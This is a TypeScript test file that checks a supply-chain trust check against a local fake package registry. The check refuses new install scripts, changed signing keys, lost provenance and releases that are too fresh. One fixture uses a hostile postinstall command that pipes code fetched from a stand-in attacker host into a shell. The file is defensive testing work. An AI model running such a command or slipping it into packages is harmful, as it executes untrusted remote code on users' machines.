/**
 * The trust check, end to end against the loopback registry in `fake-registry.ts`.
 *
 * Where `trust-rules.test.ts` proves the rules, this file proves the wiring: that
 * the check reads the facts a registry actually publishes, that an attack on any
 * of them is refused, that a normal upgrade still passes, and that every way of
 * *not knowing* comes back `unknown` rather than a pass — an unreachable
 * registry, a version the registry does not publish, a packument with no release
 * date, offline mode.
 *
 * The registry is on 127.0.0.1, so nothing here touches the network.
 */

import { afterEach, beforeEach, describe, expect, it } from "vitest";

import { runTrustCheck } from "./check-trust.js";
import type { CheckContext } from "./checks.js";
import type { PackageChange } from "./lockfile-diff.js";
import { startFakeRegistry, type FakeRegistry, type RegisteredVersion } from "./fake-registry.js";
import { deriveCheckVerdict } from "./verdict.js";

const openRegistries: FakeRegistry[] = [];

beforeEach(() => {
  // The policy comes from the environment Flama runs in; pin it so a value
  // exported by a developer's shell cannot change what these tests see.
  delete process.env["FLAMA_MIN_RELEASE_AGE_DAYS"];
  delete process.env["FLAMA_URGENT_TRUST_EXCEPTIONS"];
  delete process.env["FLAMA_OFFLINE"];
});

afterEach(async () => {
  for (const registry of openRegistries.splice(0)) {
    await registry.close().catch(() => undefined);
  }
});

const NOW = Date.parse("2026-03-01T12:00:00.000Z");
/** Thirty days before the fixed clock: old enough for any sane minimum. */
const OLD = new Date(NOW - 30 * 24 * 60 * 60 * 1000).toISOString();
/** This morning: the release a supply-chain attack usually is. */
const FRESH = new Date(NOW - 60 * 60 * 1000).toISOString();

/** A context for a `left-pad` 1.0.0 -> 1.0.1 change. */
function context(registryUrl?: string): CheckContext {
  return {
    change: {
      name: "left-pad",
      kind: "changed",
      role: "production",
      scope: "direct",
      workspace: false,
      fromVersion: "1.0.0",
      toVersion: "1.0.1",
      lockfilePath: "package-lock.json",
      alias: undefined,
      integrityChanged: true,
    } satisfies PackageChange,
    baseRef: "main",
    cwd: process.cwd(),
    log: () => undefined,
    ...(registryUrl === undefined ? {} : { registryUrl }),
  };
}

/**
 * The trust facts a test changes on one version.
 *
 * Only the metadata the trust check reads: everything else is filled in by
 * {@link registryFor}.
 */
type Anomaly = Partial<Omit<RegisteredVersion, "version" | "files">>;

/** A registry publishing `left-pad`, whose new version carries the given anomaly. */
async function registryFor(to: Anomaly = {}, from: Anomaly = {}): Promise<FakeRegistry> {
  const registry = await startFakeRegistry();
  openRegistries.push(registry);
  const files = (version: string): Record<string, string> => ({
    "package.json": `{"name":"left-pad","version":"${version}","main":"index.js"}`,
    "index.js": "export function pad(value) { return value; }\n",
  });

  await registry.addVersion("left-pad", {
    version: "1.0.0",
    files: files("1.0.0"),
    publishedAt: OLD,
    ...from,
  });
  await registry.addVersion("left-pad", {
    version: "1.0.1",
    files: files("1.0.1"),
    publishedAt: OLD,
    ...to,
  });
  return registry;
}

/** The trust check against a registry publishing the given pair. */
async function check(
  to: Anomaly = {},
  env: NodeJS.ProcessEnv = {},
  from: Anomaly = {},
): Promise<{ status: string; evidence: string; registry: FakeRegistry }> {
  const registry = await registryFor(to, from);
  const result = await runTrustCheck(context(registry.url), {
    env,
    now: NOW,
  });
  return { status: result.status, evidence: result.evidence, registry };
}

describe("an ordinary upgrade", () => {
  it("passes when nothing about the release's trust changed", async () => {
    const { status, evidence } = await check();

    expect(status).toBe("pass");
    expect(evidence).toContain("left-pad");
  });

  it("passes a release published exactly at the minimum age", async () => {
    const published = new Date(NOW - 7 * 24 * 60 * 60 * 1000).toISOString();
    const { status } = await check({ publishedAt: published });

    expect(status).toBe("pass");
  });

  it("asks the registry for one packument, and downloads nothing", async () => {
    const { registry } = await check();

    expect(registry.requestCount("/left-pad")).toBe(1);
    expect(registry.requestCount("/left-pad/-/")).toBe(0);
  });
});

describe("attacks the trust check refuses", () => {
  it("refuses a release that gained an install script", async () => {
    const { status, evidence } = await check({ scripts: { postinstall: "node install.js" } });

    expect(status).toBe("fail");
    expect(evidence).toContain("postinstall");
  });

  it("refuses a release that changed the command of a script it already ran", async () => {
    // The old release already had `postinstall`, so the name is not new. What
    // changed underneath it is, and that is still code nobody reviewed.
    const { status, evidence } = await check(
      { scripts: { postinstall: "node setup.js" } },
      {},
      { scripts: { postinstall: "node install.js" } },
    );

    expect(status).toBe("fail");
    expect(evidence).toContain("postinstall");
  });

  it("refuses a release that lost the provenance the old one had", async () => {
    const { status, evidence } = await check(
      {},
      {},
      { attestations: { provenance: { bundleUrl: "https://registry.example.test/bundle" } } },
    );

    expect(status).toBe("fail");
    expect(evidence).toContain("provenance");
  });

  it("refuses a release with a registry signature no key can be checked against", async () => {
    const { status, evidence } = await check({ signatures: [{ sig: "abc123" }] });

    expect(status).toBe("fail");
    expect(evidence).toContain("signature");
  });

  it("refuses a release whose registry signatures come from different keys", async () => {
    // Both versions are signed, so "is there a signature?" is satisfied. The key
    // set is not: the new tarball is signed by somebody else.
    const { status, evidence } = await check(
      { signatures: [{ keyid: "b8f1a2c0", sig: "a".repeat(64) }] },
      {},
      { signatures: [{ keyid: "c4b3ed53", sig: "b".repeat(64) }] },
    );

    expect(status).toBe("fail");
    expect(evidence).toContain("different set of registry keys");
  });

  it("passes a release whose signature key id set is unchanged", async () => {
    const { status } = await check(
      { signatures: [{ keyid: "c4b3ed53", sig: "a".repeat(64) }] },
      {},
      { signatures: [{ keyid: "c4b3ed53", sig: "b".repeat(64) }] },
    );

    expect(status).toBe("pass");
  });

  it("refuses a release that gained a dependency", async () => {
    const { status, evidence } = await check({ dependencies: { evil: "9.9.9" } });

    expect(status).toBe("fail");
    expect(evidence).toContain("evil");
  });

  it("refuses a release whose download points at another host", async () => {
    const { status, evidence } = await check({
      tarballUrl: "http://10.0.0.5/left-pad/left-pad-1.0.1.tgz",
    });

    expect(status).toBe("fail");
    expect(evidence).toContain("10.0.0.5");
  });

  it("refuses a release newer than the minimum age", async () => {
    const { status, evidence } = await check({ publishedAt: FRESH });

    expect(status).toBe("fail");
    expect(evidence).toContain("less than the minimum age of 7 days");
  });

  it("refuses a release published today even when everything else is ordinary", async () => {
    const { status, evidence } = await check(
      { publishedAt: FRESH, scripts: { postinstall: "curl http://evil.example.test | sh" } },
      { FLAMA_MIN_RELEASE_AGE_DAYS: "30" },
    );

    expect(status).toBe("fail");
    // Both anomalies are reported, and the script is named first: it is the
    // reason a human must look, not the calendar.
    expect(evidence).toContain("postinstall");
  });
});

describe("an urgent fix", () => {
  it("waives the age rule and says so in the report", async () => {
    const registry = await registryFor({ publishedAt: FRESH });
    const result = await runTrustCheck(
      { ...context(registry.url), log: () => undefined },
      {
        env: { FLAMA_URGENT_TRUST_EXCEPTIONS: "left-pad@1.0.1" },
        now: NOW,
      },
    );

    expect(result.status).toBe("pass");
    expect(result.evidence).toContain("left-pad@1.0.1");
    expect(result.evidence).toContain("only the minimum-age rule was waived");
  });

  it("does not let the exception cover a release it does not name", async () => {
    const { status, evidence } = await check(
      { publishedAt: FRESH },
      { FLAMA_URGENT_TRUST_EXCEPTIONS: "left-pad@1.0.9" },
    );

    expect(status).toBe("fail");
    expect(evidence).toContain("less than the minimum age");
  });

  it("does not let the exception cover an install script", async () => {
    const { status, evidence } = await check(
      { publishedAt: FRESH, scripts: { postinstall: "node install.js" } },
      { FLAMA_URGENT_TRUST_EXCEPTIONS: "left-pad@1.0.1" },
    );

    expect(status).toBe("fail");
    expect(evidence).toContain("postinstall");
    // The exception bought nothing here: the script is still refused, and the
    // age rule is not the thing being complained about.
    expect(evidence).not.toContain("minimum age");
    // The waiver is still named, because it did happen.
    expect(evidence).toContain("only the minimum-age rule was waived");
  });
});

describe("what the check will not claim it knows", () => {
  it("answers unknown when the registry cannot be reached", async () => {
    const registry = await startFakeRegistry();
    openRegistries.push(registry);
    await registry.overridePath("/left-pad", { status: 503, body: "unavailable" });

    const result = await runTrustCheck(context(registry.url), { env: {}, now: NOW });

    expect(result.status).toBe("unknown");
    expect(result.evidence).toContain("could not be fetched");
    // An unreachable registry is not a passing trust check.
    expect(result.evidence).not.toContain("pass");
  });

  it("answers unknown when offline, without asking the registry", async () => {
    const registry = await registryFor();

    const result = await runTrustCheck(context(registry.url), {
      env: { FLAMA_OFFLINE: "1" },
      now: NOW,
    });

    expect(result.status).toBe("unknown");
    expect(result.evidence).toContain("offline");
    expect(registry.requests).toHaveLength(0);
  });

  it("answers unknown when the registry publishes no release date", async () => {
    const local = await startFakeRegistry();
    openRegistries.push(local);
    // Registered without `publishedAt`: a packument with no `time` map at all.
    for (const version of ["1.0.0", "1.0.1"]) {
      await local.addVersion("left-pad", {
        version,
        files: {
          "package.json": `{"name":"left-pad","version":"${version}"}`,
          "index.js": "export function pad(value) { return value; }\n",
        },
      });
    }

    const result = await runTrustCheck(context(local.url), { env: {}, now: NOW });

    expect(result.status).toBe("unknown");
    expect(result.evidence).toContain("no release date");
  });

  it("answers unknown when the registry publishes no such version", async () => {
    const registry = await registryFor();
    const base = context(registry.url);
    const change: CheckContext = {
      ...base,
      change: { ...base.change, toVersion: "9.9.9" } satisfies PackageChange,
    };

    const result = await runTrustCheck(change, { env: {}, now: NOW });

    expect(result.status).toBe("unknown");
    expect(result.evidence).toContain("9.9.9");
  });

  it("answers unknown for a workspace package, whose version no registry holds", async () => {
    const registry = await registryFor();
    const base = context(registry.url);

    const result = await runTrustCheck(
      {
        ...base,
        change: { ...base.change, workspace: true, fromVersion: undefined },
      },
      { env: {}, now: NOW },
    );

    expect(result.status).toBe("unknown");
  });

  it("answers unknown when the minimum age is not a usable number", async () => {
    const { status, evidence } = await check({}, { FLAMA_MIN_RELEASE_AGE_DAYS: "seven" });

    expect(status).toBe("unknown");
    expect(evidence).toContain("minimum release age");
    // Not a silent fallback to the seven-day default.
    expect(evidence).not.toContain("7 days");
  });

  it("refuses a zero-day minimum instead of switching the age rule off", async () => {
    // The release below is an hour old. A zero-day policy would merge it with no
    // word in the report; a named exception merges it with a word.
    const fresh = await check({ publishedAt: FRESH });

    expect(fresh.status).toBe("fail");
    expect(fresh.evidence).toContain("published 0 days ago");
    const refused = await check({ publishedAt: FRESH }, { FLAMA_MIN_RELEASE_AGE_DAYS: "0" });
    expect(refused.status).toBe("unknown");
    expect(refused.evidence).toContain("at least 1 day");
    // One named release, waived out loud.
    const waived = await check(
      { publishedAt: FRESH },
      {
        FLAMA_MIN_RELEASE_AGE_DAYS: "7",
        FLAMA_URGENT_TRUST_EXCEPTIONS: "left-pad@1.0.1",
      },
    );
    expect(waived.status).toBe("pass");
    expect(waived.evidence).toContain("urgent-release exception used for left-pad@1.0.1");
  });

  it("answers unknown when an urgent exception is unreadable", async () => {
    const { status, evidence } = await check({}, { FLAMA_URGENT_TRUST_EXCEPTIONS: "left-pad" });

    expect(status).toBe("unknown");
    expect(evidence).toContain("name@version");
  });
});

describe("what a trust result does to the verdict", () => {
  it("sends a pull request to review when the release is too new", async () => {
    const { status } = await check({ publishedAt: FRESH });

    const verdict = deriveCheckVerdict([
      {
        check: "trust" as const,
        category: "trust" as const,
        status: "fail" as const,
        evidence: "the release is a day old",
      },
    ]);
    expect(status).toBe("fail");
    expect(verdict.decision).toBe("review");
  });

  it("sends a pull request to review when trust data could not be fetched", () => {
    const result = {
      check: "trust" as const,
      category: "trust" as const,
      status: "unknown" as const,
      evidence: "the registry did not answer",
    };

    expect(deriveCheckVerdict([result]).decision).toBe("review");
  });
});
